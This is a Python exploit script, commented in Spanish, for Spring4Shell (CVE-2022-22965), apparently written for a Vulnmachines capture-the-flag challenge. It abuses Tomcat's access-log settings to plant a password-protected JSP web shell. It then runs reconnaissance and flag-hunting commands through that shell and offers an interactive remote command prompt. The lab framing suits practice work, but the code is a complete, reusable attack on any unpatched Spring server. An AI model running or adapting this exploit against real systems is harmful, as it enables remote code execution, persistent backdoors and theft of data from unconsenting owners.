#!/usr/bin/env python3
import requests
import sys
import time
from urllib.parse import quote, urljoin

def print_banner():
    print("""
    ╔═══════════════════════════════════════════╗
    ║     Spring4Shell Exploit - Vulnmachines   ║
    ║          CVE-2022-22965                   ║
    ╚═══════════════════════════════════════════╝
    """)

def exploit_spring4shell(target_url):
    """Explota Spring4Shell en el objetivo de Vulnmachines"""
    
    print(f"[*] Target: {target_url}")
    
    # Headers necesarios para el exploit
    headers = {
        "suffix": "%>//",
        "c1": "Runtime",
        "c2": "<%",
        "DNT": "1",
        "Content-Type": "application/x-www-form-urlencoded"
    }
    
    # Payload JSP que ejecutará comandos
    shell_content = """<%@ page import="java.util.*,java.io.*"%>
<%
if (request.getParameter("pwd") != null && request.getParameter("pwd").equals("vulnmachines")) {
    out.println("<pre>");
    String cmd = request.getParameter("cmd");
    Process p = Runtime.getRuntime().exec(cmd);
    OutputStream os = p.getOutputStream();
    InputStream in = p.getInputStream();
    DataInputStream dis = new DataInputStream(in);
    String disr = dis.readLine();
    while ( disr != null ) {
        out.println(disr);
        disr = dis.readLine();
    }
    out.println("</pre>");
}
%>"""
    
    # Parámetros para modificar el AccessLogValve
    data = {
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern": shell_content,
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".jsp",
        "class.module.classLoader.resources.context.parent.pipeline.first.directory": "webapps/ROOT",
        "class.module.classLoader.resources.context.parent.pipeline.first.prefix": "vulnshell",
        "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": ""
    }
    
    print("[*] Enviando exploit...")
    
    try:
        # Enviar el exploit
        response = requests.post(target_url, headers=headers, data=data, timeout=10)
        print(f"[+] Exploit enviado. Status: {response.status_code}")
        
        # Esperar a que se escriba el archivo
        print("[*] Esperando a que se escriba el shell...")
        time.sleep(3)
        
        # Verificar si el shell fue creado
        shell_url = urljoin(target_url, "/vulnshell.jsp")
        print(f"[*] Verificando shell en: {shell_url}")
        
        test_url = f"{shell_url}?pwd=vulnmachines&cmd=id"
        test_response = requests.get(test_url, timeout=5)
        
        if test_response.status_code == 200 and "<pre>" in test_response.text:
            print(f"[+] ¡Shell creado exitosamente!")
            print(f"[+] URL del shell: {shell_url}?pwd=vulnmachines&cmd=<comando>")
            return shell_url
        else:
            print("[-] No se pudo verificar el shell")
            return None
            
    except Exception as e:
        print(f"[-] Error: {e}")
        return None

def buscar_flag(shell_url):
    """Busca la flag en el sistema comprometido"""
    print("\n[*] Buscando la flag...")
    
    comandos = [
        "whoami",
        "pwd",
        "ls -la",
        "ls -la /",
        "find / -name '*flag*' -type f 2>/dev/null | head -20",
        "find / -name '*.txt' 2>/dev/null | grep -i flag | head -20",
        "cat /flag.txt 2>/dev/null",
        "cat /root/flag.txt 2>/dev/null",
        "cat /home/*/flag.txt 2>/dev/null",
        "find /var -name '*flag*' 2>/dev/null | head -10",
        "find /opt -name '*flag*' 2>/dev/null | head -10",
        "find /tmp -name '*flag*' 2>/dev/null | head -10",
        "grep -r 'Spring4Shell{' / 2>/dev/null | head -5"
    ]
    
    for cmd in comandos:
        print(f"\n[*] Ejecutando: {cmd}")
        try:
            url = f"{shell_url}?pwd=vulnmachines&cmd={quote(cmd)}"
            response = requests.get(url, timeout=10)
            
            if response.status_code == 200 and "<pre>" in response.text:
                # Extraer contenido entre <pre> tags
                start = response.text.find("<pre>") + 5
                end = response.text.find("</pre>")
                if start > 4 and end > start:
                    output = response.text[start:end].strip()
                    if output:
                        print(output)
                        
                        # Verificar si encontramos la flag
                        if "Spring4Shell{" in output or "flag{" in output or "FLAG{" in output:
                            print(f"\n[+] ¡FLAG ENCONTRADA!")
                            return True
        except Exception as e:
            print(f"[-] Error: {e}")
    
    return False

def shell_interactivo(shell_url):
    """Proporciona un shell interactivo"""
    print("\n[+] Shell interactivo. Escribe 'exit' para salir.")
    print("[+] Comandos útiles: ls, pwd, cat, find, grep")
    
    while True:
        try:
            cmd = input("\n$ ")
            if cmd.lower() == 'exit':
                break
            
            url = f"{shell_url}?pwd=vulnmachines&cmd={quote(cmd)}"
            response = requests.get(url, timeout=10)
            
            if response.status_code == 200 and "<pre>" in response.text:
                start = response.text.find("<pre>") + 5
                end = response.text.find("</pre>")
                if start > 4 and end > start:
                    output = response.text[start:end].strip()
                    print(output)
            else:
                print("[-] Error ejecutando comando")
                
        except KeyboardInterrupt:
            print("\n[*] Saliendo...")
            break
        except Exception as e:
            print(f"[-] Error: {e}")

def main():
    print_banner()
    
    if len(sys.argv) < 2:
        print(f"Uso: {sys.argv[0]} <URL> [-i para shell interactivo]")
        print(f"Ejemplo: {sys.argv[0]} http://spring4shell.vulnmachines.com:8880/")
        sys.exit(1)
    
    target_url = sys.argv[1]
    interactive = len(sys.argv) > 2 and sys.argv[2] == '-i'
    
    # Ejecutar el exploit
    shell_url = exploit_spring4shell(target_url)
    
    if shell_url:
        print("\n[+] Explotación exitosa!")
        
        if not interactive:
            # Buscar la flag automáticamente
            buscar_flag(shell_url)
        else:
            # Modo shell interactivo
            shell_interactivo(shell_url)
    else:
        print("\n[-] La explotación falló.")
        print("[!] Posibles causas:")
        print("    - El servidor no es vulnerable")
        print("    - El servidor está parcheado")
        print("    - WAF bloqueando el exploit")

if __name__ == "__main__":
    main()